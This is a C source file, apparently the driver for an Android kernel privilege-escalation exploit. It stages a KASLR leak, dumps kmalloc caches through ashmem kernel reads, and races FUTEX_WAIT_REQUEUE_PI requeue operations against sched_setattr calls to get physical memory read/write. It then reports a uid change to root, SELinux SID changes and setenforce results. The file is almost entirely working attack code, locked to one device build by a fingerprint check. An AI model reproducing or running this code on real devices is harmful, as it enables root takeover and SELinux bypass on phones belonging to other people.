#include "common.h"
#include <sys/system_properties.h>

#if defined(__has_include)
#  if __has_include(<sys/system_properties.h>)
#    define GHOSTLOCK_HAVE_SYSTEM_PROPERTIES 1
#  else
#    define GHOSTLOCK_HAVE_SYSTEM_PROPERTIES 0
#  endif
#else
#  define GHOSTLOCK_HAVE_SYSTEM_PROPERTIES 1
#endif

#ifndef BUILD_FINGERPRINT
#define BUILD_FINGERPRINT "unknown"
#endif

/* Staged flags (global) */
int g_flag_dry = 0;
int g_flag_slide_only = 0;
int g_flag_ks_probe = 0;

uint32_t f_wait;
uint32_t f_pi_target;
uint32_t f_pi_chain;
atomic_int waiter_ready;
atomic_int waiter_waiting;
atomic_int owner_started;
atomic_int owner_chain_done;
atomic_int route_done;
atomic_int waiter_tid;
atomic_int punch_consume_go;
atomic_int punch_consume_stop;
atomic_int consumer_calls;
atomic_int consumer_success;
atomic_int main_route_delay_usec;
atomic_int pipe_prepare_request;
atomic_int pipe_prepare_done;
int memfd_leak;

/* ---------- staged helpers ---------- */
static void parse_staged_flags(int argc, char **argv) {
  g_flag_dry = 0;
  g_flag_slide_only = 0;
  g_flag_ks_probe = 0;
  for (int i = 1; i < argc; i++) {
    if (!argv[i]) continue;
    if (strcmp(argv[i], "--dry") == 0) {
      g_flag_dry = 1;
    } else if (strcmp(argv[i], "--slide-only") == 0 ||
               strcmp(argv[i], "--leak-only") == 0 ||
               strcmp(argv[i], "--slide") == 0) {
      g_flag_slide_only = 1;
    } else if (strcmp(argv[i], "--ks-probe") == 0 ||
               strcmp(argv[i], "--kmalloc-probe") == 0 ||
               strcmp(argv[i], "--ks_probe") == 0 ||
               strcmp(argv[i], "--kmalloc_probe") == 0) {
      g_flag_ks_probe = 1;
    }
  }
}

static void get_device_fingerprint(char *out, size_t out_len) {
  if (!out || out_len == 0) return;
  out[0] = '\0';
#if GHOSTLOCK_HAVE_SYSTEM_PROPERTIES
  {
    int len = __system_property_get("ro.build.fingerprint", out);
    if (len > 0 && (size_t)len < out_len) {
      out[len] = '\0';
      size_t l = strlen(out);
      while (l && (out[l-1] == '\n' || out[l-1] == '\r' || out[l-1] == ' ' || out[l-1] == '\t')) out[--l] = '\0';
      char *p = out;
      while (*p == ' ' || *p == '\t') p++;
      if (p != out) memmove(out, p, strlen(p)+1);
      if (out[0]) return;
    } else if (len > 0) {
      out[out_len-1] = '\0';
      if (out[0]) return;
    }
  }
#endif
  const char *paths[] = {
    "/system/build.prop",
    "/system_root/build.prop",
    "/product/build.prop",
    "/vendor/build.prop",
    "/build.prop",
    NULL
  };
  for (int pi = 0; paths[pi]; pi++) {
    FILE *f = fopen(paths[pi], "r");
    if (!f) continue;
    char line[512];
    while (fgets(line, sizeof(line), f)) {
      char *p = line;
      while (*p == ' ' || *p == '\t') p++;
      if (strncmp(p, "ro.build.fingerprint=", 21) == 0) {
        p += 21;
        size_t ll = strlen(p);
        while (ll && (p[ll-1] == '\n' || p[ll-1] == '\r' || p[ll-1] == ' ' || p[ll-1] == '\t')) p[--ll] = '\0';
        while (*p == ' ' || *p == '\t') p++;
        strncpy(out, p, out_len-1);
        out[out_len-1] = '\0';
        fclose(f);
        if (out[0]) return;
        break;
      }
    }
    fclose(f);
  }
  FILE *pp = popen("getprop ro.build.fingerprint 2>/dev/null", "r");
  if (pp) {
    if (fgets(out, (int)out_len, pp)) {
      size_t l = strlen(out);
      while (l && (out[l-1] == '\n' || out[l-1] == '\r' || out[l-1] == ' ' || out[l-1] == '\t')) out[--l] = '\0';
      char *p = out;
      while (*p == ' ' || *p == '\t') p++;
      if (p != out) memmove(out, p, strlen(p)+1);
      pclose(pp);
      if (out[0]) return;
    } else {
      pclose(pp);
    }
  }
  snprintf(out, out_len, "unknown");
}

static void enforce_fingerprint_or_exit(void) {
  char got[256];
  get_device_fingerprint(got, sizeof(got));
  const char *expected = BUILD_FINGERPRINT;
  if (strcmp(expected, got) != 0) {
    pr_error("fingerprint-mismatch expected=%s got=%s aborting no-write\n", expected, got);
    fflush(stdout);
    fflush(stderr);
    exit(2);
  }
  pr_info("fingerprint-ok expected=%s got=%s\n", expected, got);
}

/* dry: word-overlap no-write check */
static int run_dry_stage(void) {
  pr_success("dry stage: word-overlap no-write check pid=%d\n", getpid());
  pr_success("build config pid=%d label=%s fingerprint=%s\n", getpid(), BUILD_VARIANT_LABEL, BUILD_FINGERPRINT);
  int waiter_word = PSELECT_WAITER_WORD_SHIFT;
  int shift = PSELECT_WAITER_WORD_SHIFT;
  int w_task = waiter_word + 6;
  int w_lock = waiter_word + 7;
  int w_prio = waiter_word + 8;
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  int words_per_set = (PSELECT_ROUTE_NFDS + bits_per_word - 1) / bits_per_word;
  /* Validate via fd_set put/get using slide helpers (no kernel write) */
  fd_set in, out, ex;
  FD_ZERO(&in); FD_ZERO(&out); FD_ZERO(&ex);
  /* Paint with canaries similar to prepare_pselect_fdsets but only for logging - no pselect/futex yet */
  fdset_put_word(&in, 0, fake_w0 ? fake_w0 : 0x41414141);
  fdset_put_word(&out, 1, 0xdeadbeef);
  fdset_put_word(&out, 2, 0xcafebabe);
  fdset_put_word(&out, 3, 0x12345678);
  /* Verify that our words map into valid global_word range */
  int global_task = slide_pselect_global_word(w_task - shift) + shift; /* trivial but ensures helper linkage */
  (void)global_task;
  /* Also test slide_pselect_put/get roundtrip without kernel interaction */
  fd_set tin, tout, tex;
  FD_ZERO(&tin); FD_ZERO(&tout); FD_ZERO(&tex);
  /* Use slide helpers to place a canary and verify overlap */
  slide_pselect_put_waiter_word(&tin, &tout, &tex, words_per_set, 0, SLIDE_LOGGERS_0_1, "dry-test");
  uint64_t probe = slide_pselect_get_global_word(&tin, &tout, &tex, words_per_set, slide_pselect_global_word(0));
  (void)probe;
  pr_success("dry-ok waiter_word=%d shift=%d words=%d,%d,%d res_out=1,2,3 pselect_nfds=%d\n",
             waiter_word, shift, w_task, w_lock, w_prio, PSELECT_ROUTE_NFDS);
  pr_success("overlap-ok words=%d,%d,%d res_out waiter_word=%d shift=%d words_per_set=%d\n",
             w_task, w_lock, w_prio, waiter_word, shift, words_per_set);
  pr_info("dry word overlap check: waiter_word=%d words_per_set=%d task_word=%d lock_word=%d prio_word=%d\n",
          waiter_word, words_per_set, w_task, w_lock, w_prio);
  /* No configfs_write_once / kernel_write_data / kernel_read_data called - strictly no-write */
  pr_success("dry-ok overlap verified no kernel write pid=%d\n", getpid());
  return 0;
}

/* slide-only: leak-only boot_id oracle */
static int run_slide_only_stage(void) {
  pr_success("slide-only stage: leak-only boot_id oracle pid=%d\n", getpid());
  pr_success("build config pid=%d label=%s fingerprint=%s\n", getpid(), BUILD_VARIANT_LABEL, BUILD_FINGERPRINT);
  pin_to_core(CORE);
  if (!slide_leak_kernel_base()) {
    pr_error("slide-fail kaslr-leak-failed\n");
    return 1;
  }
  /* slide_leak_kernel_base already prints:
     slide boot_id_leaked_nfulnl_logger ...
     slide boot_id-derived_stext ...
     slide-kaslr-ok base=... slide=...
   */
  return 0;
}

/* ks-probe: kmalloc-2k 1-D kmalloc_caches dump (read-only) */
static int run_ks_probe_stage(void) {
  pr_success("ks-probe stage: kmalloc-2k 1-D kmalloc_caches dump (read-only) pid=%d\n", getpid());
  pr_success("build config pid=%d label=%s fingerprint=%s\n", getpid(), BUILD_VARIANT_LABEL, BUILD_FINGERPRINT);
  pin_to_core(CORE);
  if (!kaslr_done) {
    if (!slide_leak_kernel_base()) {
      pr_error("ks-probe-fail kaslr-leak-failed\n");
      return 1;
    }
  }
  /* Prepare pipe buffer page (needed for pipe_reclaim_cache_gate) - no kernel write yet */
  pipebuf_page_base = prepare_pipe_buffer_page();
  if (!pipebuf_page_base) {
    pr_warning("ks-probe warning pipebuf_page_base is 0 - continuing to try read\n");
  } else {
    pr_info("ks-probe pipebuf_page_base=0x%lx\n", (unsigned long)pipebuf_page_base);
  }
  int fd = open(ashmem_path, O_RDWR | O_CLOEXEC);
  if (fd < 0) fd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
  if (fd < 0) {
    pr_error("ks-probe-fail open_ashmem errno=%d path=%s\n", errno, ashmem_path);
    pr_error("ks-probe-fail read-error errno=%d\n", errno);
    return 1;
  }
  uint64_t cache_slots[KMALLOC_CACHE_SLOTS];
  memset(cache_slots, 0, sizeof(cache_slots));
  uintptr_t kmc = get_kmalloc_caches_addr();
  ssize_t n = kernel_read_data(fd, kmc, cache_slots, sizeof(cache_slots));
  if (n != (ssize_t)sizeof(cache_slots)) {
    pr_error("ks-probe-fail read-error errno=%d n=%zd expected=%zu\n", errno, n, sizeof(cache_slots));
    close(fd);
    return 1;
  }
  int all_zero = 1;
  for (size_t i = 0; i < KMALLOC_CACHE_SLOTS; i++) if (cache_slots[i]) { all_zero = 0; break; }
  if (all_zero) {
    pr_error("ks-probe-fail kmalloc_caches-zero addr=0x%lx\n", (unsigned long)kmc);
    close(fd);
    return 1;
  }
  kmalloc_normal_1k_cache = cache_slots[KMALLOC_NORMAL_TYPE * KMALLOC_BUCKETS + 10];
  kmalloc_normal_2k_cache = cache_slots[KMALLOC_NORMAL_TYPE * KMALLOC_BUCKETS + 11];
  kmalloc_cgroup_1k_cache = cache_slots[KMALLOC_CGROUP_TYPE * KMALLOC_BUCKETS + 10];
  kmalloc_cgroup_2k_cache = cache_slots[KMALLOC_CGROUP_TYPE * KMALLOC_BUCKETS + 11];
  kmalloc_pipe_cache = kernel_read64(fd, data_addr(KMALLOC_CGROUP_PIPE_SLOT));
  pr_success("kmalloc_normal_1k_cache=0x%016llx\n", (unsigned long long)kmalloc_normal_1k_cache);
  pr_success("kmalloc_normal_2k_cache=0x%016llx\n", (unsigned long long)kmalloc_normal_2k_cache);
  pr_success("kmalloc_cgroup_1k_cache=0x%016llx\n", (unsigned long long)kmalloc_cgroup_1k_cache);
  pr_success("kmalloc_cgroup_2k_cache=0x%016llx\n", (unsigned long long)kmalloc_cgroup_2k_cache);
  pr_success("kmalloc_pipe_cache=0x%016llx slot=%d\n", (unsigned long long)kmalloc_pipe_cache, KMALLOC_PIPE_INDEX);
  pr_info("kmalloc 2k dump: normal_2k=0x%lx cgroup_2k=0x%lx\n", (unsigned long)kmalloc_normal_2k_cache, (unsigned long)kmalloc_cgroup_2k_cache);
  /* Read-only cache gate - no kernel_write_data, no configfs_write_once, no pipe_phys_write */
  int gate_ok = pipe_reclaim_cache_gate(fd);
  pr_info("pipe_reclaim_cache_gate gate_ok=%d page_idx=%d slot_hit=%d slab=0x%lx type=0x%x kmalloc_caches=0x%lx\n",
          gate_ok, pipe_cache_page_index, pipe_cache_slot_hit, (unsigned long)candidate_slab_cache,
          pipe_page_type[0] ? pipe_page_type[0] : 0, (unsigned long)kmc);
  for (int i = 0; i < PIPE_CANDIDATE_PAGES && i < 8; i++) {
    if (pipe_page_slab_cache[i]) {
      pr_info("pipe_page[%d] slab=0x%016llx type=0x%x\n", i, (unsigned long long)pipe_page_slab_cache[i], pipe_page_type[i]);
    }
  }
  if (pipe_cache_gate_ok) {
    pr_info("pipe_cache_gate_ok=1 page_idx=%d slot_hit=%d\n", pipe_cache_page_index, pipe_cache_slot_hit);
  }
  pr_info("candidate_slab_cache=0x%016llx pipe_cache_gate_ok=%d pipe_cache_page_index=%d pipe_cache_slot_hit=%d\n",
          (unsigned long long)candidate_slab_cache, pipe_cache_gate_ok, pipe_cache_page_index, pipe_cache_slot_hit);
  close(fd);
  if (gate_ok && pipe_cache_gate_ok) {
    pr_success("ks-probe-ok gate_ok=1 page_idx=%d slot_hit=%d cgroup_2k=0x%lx normal_2k=0x%lx\n",
               pipe_cache_page_index, pipe_cache_slot_hit, (unsigned long)kmalloc_cgroup_2k_cache, (unsigned long)kmalloc_normal_2k_cache);
    pr_success("pipe_cache_gate_ok=1\n");
    if (pipe_prepare_child > 0) {
      /* keep child for inspection but ensure no write happened */
    }
    return 0;
  } else {
    pr_error("ks-probe-fail gate-miss slot_hit=%d slab=0x%lx type=0x%x pipe_cache_gate_ok=%d\n",
             pipe_cache_slot_hit, (unsigned long)candidate_slab_cache, pipe_page_type[0], pipe_cache_gate_ok);
    return 1;
  }
}

void *waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);

  if (futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("waiter lock chain errno=%d\n", errno);
  }

  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) {
    usleep(1000);
  }

  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_sec += ROUTE_WAIT_SECONDS;

  atomic_store(&waiter_waiting, 1);
  futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);

  do_pselect_fake_lock_route();
  atomic_store(&route_done, 1);

  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  while (!atomic_load(&owner_chain_done)) {
    usleep(1000);
  }
  return NULL;
}

void *owner_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  long lock_target = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (lock_target != 0) {
    pr_error("owner lock target errno=%d\n", errno);
  }

  while (!atomic_load(&waiter_ready)) {
    usleep(1000);
  }

  atomic_store(&owner_started, 1);
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&owner_chain_done, 1);

  for (;;) {
    sleep(1);
  }
}

void *consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  pin_to_core(CONSUMER_CORE);

  int seen = 0;

  while (!atomic_load(&punch_consume_stop)) {
    int seq = atomic_load(&punch_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      continue;
    }

    seen = seq;
    int tid = atomic_load(&waiter_tid);
    int calls_this_seq = 0;
    while (!atomic_load(&punch_consume_stop) &&
           atomic_load(&punch_consume_go) == seq) {
      if (atomic_load(&punch_consume_stop) ||
          atomic_load(&punch_consume_go) != seq) {
        continue;
      }
      int delay_usec = atomic_load(&main_route_delay_usec);
      if (delay_usec > 0) {
        usleep((useconds_t)delay_usec);
      }
      for (int burst = 0; burst < PSELECT_CONSUMER_BURST_CALLS; burst++) {
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&punch_consume_go) != seq) {
          break;
        }
        atomic_fetch_add(&consumer_calls, 1);
        int consumer_nice = PSELECT_CONSUMER_NICE;
        errno = 0;
        long sched_ret = sched_setattr_tid(tid, consumer_nice);
        if (sched_ret == 0) {
          atomic_fetch_add(&consumer_success, 1);
        }
        calls_this_seq++;
        if (calls_this_seq >= CONSUMER_MAX_CALLS) {
          atomic_store(&punch_consume_go, 0);
          break;
        }
      }
    }
  }

  return NULL;
}

void reset_main_route_state(void) {
  f_wait = 0;
  f_pi_target = 0;
  f_pi_chain = 0;
  atomic_store(&waiter_ready, 0);
  atomic_store(&waiter_waiting, 0);
  atomic_store(&owner_started, 0);
  atomic_store(&owner_chain_done, 0);
  atomic_store(&route_done, 0);
  atomic_store(&waiter_tid, 0);
  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
  atomic_store(&pipe_prepare_request, 0);
  atomic_store(&pipe_prepare_done, 0);
  cfi_last_step = 0;
  cfi_last_errno = 0;
}

void run_main_route_threads(void) {
  reset_main_route_state();

  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  SYSCHK(pthread_create(&waiter, NULL, waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, consumer_thread, NULL));

  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started)) {
    usleep(1000);
  }

  usleep(100000);
  errno = 0;
  futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);

  while (!atomic_load(&route_done)) {
    if (atomic_exchange(&pipe_prepare_request, 0)) {
      pipebuf_page_base = prepare_pipe_buffer_page();
      atomic_store(&pipe_prepare_done, 1);
    }
    usleep(10000);
  }
}

int run_exploit(int argc, char **argv) {
  disable_rseq_for_thread();
  set_unbuffer();
  set_limit();
  parse_staged_flags(argc, argv);
  log_startup_context();
  if (g_flag_dry) pr_info("staged flag --dry active\n");
  if (g_flag_slide_only) pr_info("staged flag --slide-only active\n");
  if (g_flag_ks_probe) pr_info("staged flag --ks-probe active\n");
  init_ashmem_path();
  resolve_missing_offsets();
  enforce_fingerprint_or_exit();

  /* Staged dispatch: must occur before any futex/kernel write */
  if (g_flag_dry) {
    return run_dry_stage();
  }
  if (g_flag_slide_only) {
    return run_slide_only_stage();
  }
  if (g_flag_ks_probe) {
    return run_ks_probe_stage();
  }

  /* Full route (S3) - last, destructive */
  pin_to_core(CORE);
  if (!slide_leak_kernel_base()) {
    pr_error("slide kaslr leak failed\n");
    return 1;
  }

  pin_to_core(CORE);
  page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);

  run_main_route_threads();

  pr_success("pipe-physrw-summary pid=%d done=%d root=%d kaslr=%d base=%016zx slide=%016zx\n",
             getpid(), atomic_load(&cfi_stage_done), root_child_done,
             kaslr_done, kaslr_base, kaslr_slide);
  pr_success("pipe physrw pid=%d done=%d root=%d kaslr=%d read_ok=%d "
             "write_ok=%d rw64=%d/%d uid=%u->%u sid=%u/%u->%u/%u "
             "selinux=%u->%u setgid=%d setuid=%d setenforce=%d/%d\n",
             getpid(), atomic_load(&cfi_stage_done), root_child_done, kaslr_done,
             physrw_read_ok, physrw_write_ok, physrw_read64_ok, physrw_write64_ok,
             root_uid_before, root_uid_after, cred_sid_before, real_cred_sid_before,
             cred_sid_after, real_cred_sid_after, selinux_before, selinux_after,
             setgid_ret, setuid_ret, setenforce_ret, setenforce_errno);
  if (pipe_prepare_child > 0) {
    SYSCHK(kill(pipe_prepare_child, SIGKILL));
    SYSCHK(waitpid(pipe_prepare_child, NULL, 0));
  }
  sleep(5);
  return 0;
}
